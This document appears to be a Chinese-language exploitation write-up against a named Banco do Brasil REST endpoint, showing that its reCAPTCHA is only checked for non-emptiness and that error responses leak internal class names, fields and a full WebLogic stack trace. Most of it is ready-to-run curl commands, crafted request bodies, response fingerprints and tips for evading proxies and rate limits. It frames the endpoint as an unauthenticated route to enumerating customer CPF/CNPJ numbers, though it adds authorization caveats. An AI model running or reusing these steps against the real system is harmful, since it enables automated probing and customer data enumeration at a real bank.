# Banco do Brasil PBB —— `/pbb/rest/WsHsSimuladores/sm/cli` 未认证：reCAPTCHA 仅非空检查 + Jackson/WebLogic 全栈泄露

## 0. 结论

单个匿名 POST 端点，几发请求拿三件事：

| 发 | body | 结果 | 得到什么 |
|---|---|---|---|
| 1 | `{"foo":"bar"}` | 400 / ~337B | Jackson 原文：内部请求类名 + 3 个合法字段名 |
| 2 | `{}` | 500 / ~9981B | 完整 Java 栈 + 内部方法/行号 + `weblogic.servlet.internal.*` 帧 |
| 3 | 含任意非空 `tokenCaptcha` 的完整业务 body | 500 / ~10441B | 栈推进到下游客户核验方法 = captcha 被绕过 |

第 3 发当次因上游「conexão segura」服务不可用而返回固定 500，**未取得客户数据**；但请求已穿过 captcha 进入真实核验逻辑，属可复现的 captcha 控制失效 + 未认证信息泄露。上游恢复后即为未认证 CPF/CNPJ 客户存在性核验面（PII 枚举），复用前必须先确认该目标的授权范围与当地合规要求。

## 1. 前置条件

- `https://<HOST>/pbb/rest/WsHsSimuladores/sm/cli` 可达（同类门户常见形态：`/pbb/rest/<serviço>/sm/cli`）。
- 零账号、零 Cookie、零 Token；只需 `Content-Type: application/json`。
- 本机走 HTTP 代理/代理池时**串行、≥10s/请求**；否则易被边缘策略截断或命中代理页。

## 2. 复现步骤

### 2.1 第 1 发 —— 泄露内部请求模型（最快定性）

```bash
curl -sk --noproxy '*' -D h1.txt -o b1.txt -X POST \
  -H 'Content-Type: application/json' \
  --data '{"foo":"bar"}' \
  https://<HOST>/pbb/rest/WsHsSimuladores/sm/cli
```

判据（HTTP 400）：

```
Unrecognized field "foo" (class br.com.bb.rest.h003.util.Operacao70937),
not marked as ignorable (3 known properties: "tokenCaptcha", "controleEntrada", "entrada")
```

由此得到请求模型：

```
Operacao70937 {
  tokenCaptcha      : string        # 前端 reCAPTCHA token
  controleEntrada {                  # 渠道/调用方上下文
    codCpf, prgChamador, usuario, sysChamador
  }
  entrada {
    codCpfCgcE        : string       # 客户 CPF/CNPJ
  }
}
```

### 2.2 第 2 发 —— 泄露完整堆栈，确认 Oracle WebLogic

```bash
curl -sk --noproxy '*' -D h2.txt -o b2.txt -X POST \
  -H 'Content-Type: application/json' \
  --data '{}' \
  https://<HOST>/pbb/rest/WsHsSimuladores/sm/cli
```

观测：HTTP 500、`application/json`、约 9981 字节；body 形如

```json
{"cause":null,
 "stackTrace":[
   {"methodName":"verificaSeCliente","fileName":"WsHsSimuladores.java","lineNumber":59, "...":"..."},
   {"className":"weblogic.servlet.internal.*", "...":"..."}
 ],
 "message":"Re-captcha inválido! tente novamente!"}
```

要点：内部包名/类名/方法名/行号全量外泄；容器帧证明运行时是 **Oracle WebLogic**（容器级 CVE 收敛依据）。

### 2.3 第 3 发 —— 证明 captcha 未在 JSON 路径强制（核心）

```bash
curl -sk --noproxy '*' -D h3.txt -o b3.txt -X POST \
  -H 'Content-Type: application/json' \
  --data '{"tokenCaptcha":"x",
           "controleEntrada":{"codPfh":"","prgChamador":"","usuario":"","sysChamador":""},
           "entrada":{"codCpfCgcE":"<合法格式CPF/CNPJ>"}}' \
  https://<HOST>/pbb/rest/WsHsSimuladores/sm/cli
```

观测：HTTP 500、约 10441 字节，栈顶已变化：

```
stackTrace[0] = SimuladorFinanceiroVeiculo#verificaSeCorrentista:<行号>
stackTrace[1] = WsHsSimuladores#verificaSeCliente:69      # 已越过 captcha 判定帧(59)
message      = "Ocorreu uma indisponibilidade com nossa conexão segura..."
```

**判据不是状态码，而是栈的推进**：第 2 发停在 captcha 判定（59 行，message 为「Re-captcha inválido」）；第 3 发的 `tokenCaptcha` 是任意串 `"x"`，却进入了 `verificaSeCorrentista` —— 说明该 JSON 路径上没有真正校验 reCAPTCHA 结果。

## 3. 判据汇总

| 现象 | 判定 |
|---|---|
| 400 + `class <包名>` + `(N known properties: ...)` | 内部 DTO/字段清单泄露成立 |
| 500 + `stackTrace` + 业务类行号 + 容器帧 | 完整堆栈与运行时栈泄露成立 |
| 任意 `tokenCaptcha` 后栈推进到下游业务方法 | captcha 未强制成立 |
| 固定 500「上游不可用」且未返回客户字段 | 客户数据面**未**验证，只能记 captcha/信息泄露，不得声称 PII 泄露 |

## 4. 失败/误判排查

1. 拿到 1~3KB HTML、内容像网关提示 → 命中代理/边缘拦截页，加 `--noproxy '*'` 或换出口重试。
2. 403/429 → 降频（≥10s/请求、单线程），必要时换出口 IP。
3. 第 3 发栈与第 2 发完全一致 → 该实例 captcha 强校验，本条不成立（换其它 `sm/cli` 服务或收手）。
4. 第 3 发固定 500 上游错误 → **不是判死信号**：captcha 绕过已成立，把接口列为上游恢复后的优先级复测项。
5. 复测 PII 面时务必低频、单号码、且目标授权允许；不要批量枚举真实客户号。

## 5. 可复用要点

- Java + Jackson 的 REST 端点，先用「合法字段 + 一个未知字段」一发拿模型，再发 `{}` 拿栈 —— 两步都匿名、几乎无损。
- 判断 captcha 是否真强制，不要看返回码/message，要看**栈顶帧与是否进入下游业务方法**，必要时对比两次栈的行号。
- 叠加 StackTrace 中的容器帧（本例 WebLogic）做技术栈收敛，再对照该容器版本的历史 CVE 排面。

## 6. 精确复验：不是「未强制」，而是「只做非空存在性检查」（2026-11-14）

固定 body（仅切换 `tokenCaptcha`，其余不变）：`controleEntrada` 四字段空串 + `entrada.codCpfCgcE=00000000000`（假值）。

```bash
BODY_A='{"tokenCaptcha":<X>,"controleEntrada":{"codCpf":"","prgChamador":"","usuario":"","sysChamador":""},"entrada":{"codCpfCgcE":"00000000000"}}'
# 对 X 轮换：省略键 / "" / null / "xR7qP2mZ9L" / 110B base64 形态假 token / 10000 个 "A" / 12345
curl -sk --noproxy '*' -o r.out -w '%{http_code} %{size_download}\n' \
  -X POST -H 'Content-Type: application/json' --data "$BODY_A" \
  https://<HOST>/pbb/rest/WsHsSimuladores/sm/cli
md5sum r.out
```

### 分支 A —— captcha 闸拒绝（空值）

| tokenCaptcha | 响应 |
|---|---|
| 键省略 | 500 / 9981B / md5=497f26e467 / `message="Re-captcha inválido! tente novamente!"` / `stack[0]=WsHsSimuladores#verificaSeCliente:59` |
| `""` | 与上逐字节相同 |
| `null` | 与上逐字节相同 |

### 分支 B —— 已越过 captcha，进入真实业务（任意非空）

| tokenCaptcha | 响应 |
|---|---|
| `"xR7qP2mZ9L"` | 500 / 10441B / md5=b02f760f4a / `message="Ocorreu uma indisponibilidade com nossa conexão segura..."` / `stack[0]=SimuladorFinanceiroVeiculo#verificaSeCorrentista:164`, `stack[1]=WsHsSimuladores#verificaSeCliente:69` |
| 110B base64 形态假 token | 与上逐字节相同 |
| 10000 个 `"A"` | 与上逐字节相同 ← **垃圾串通过即证服务端未向 Google 验签** |
| JSON 数字 `12345` | 同业务帧（Jackson 强转 String；md5 仅因容器帧行号略异） |

结论修正：此前记为「未在 JSON 路径强制」，精确说法是**只做 `tokenCaptcha` 非空 String 存在性检查，不做任何服务端验签**。因此攻击者无需解验证码即可自动化批量调用该客户核验接口。

### entrada 解析旁证

| 变体 | 响应 |
|---|---|
| 只传 tokenCaptcha、省略 `entrada` | 500 / 61042B 通用 HTML 错误页 |
| `entrada="NOT_AN_OBJECT"` | 400 / 380B：`Cannot construct instance of br.com.bb.rest.h003.util.Entrada ... (through reference chain: br.com.bb.rest.h003.util.Operacao70937["entrada"])` |
| `entrada.codCpfCgcE="ABCDEFGHIJK"` | 500 / 10441B，与分支 B 一致（上游不可用，CPF 取值当前无分叉，**不能**据此判别号码有效性） |

### 当前可利用边界

上游「conexão segura」服务不可用 → 分支 B 停在 `verificaSeCorrentista:164` 固定 500，未返回客户数据。上游恢复即可用于 CPF/CNPJ 客户存在性枚举/撞库，属未认证 + 可自动化。复测须授权、单号、低频；不得批量拉取真实客户号。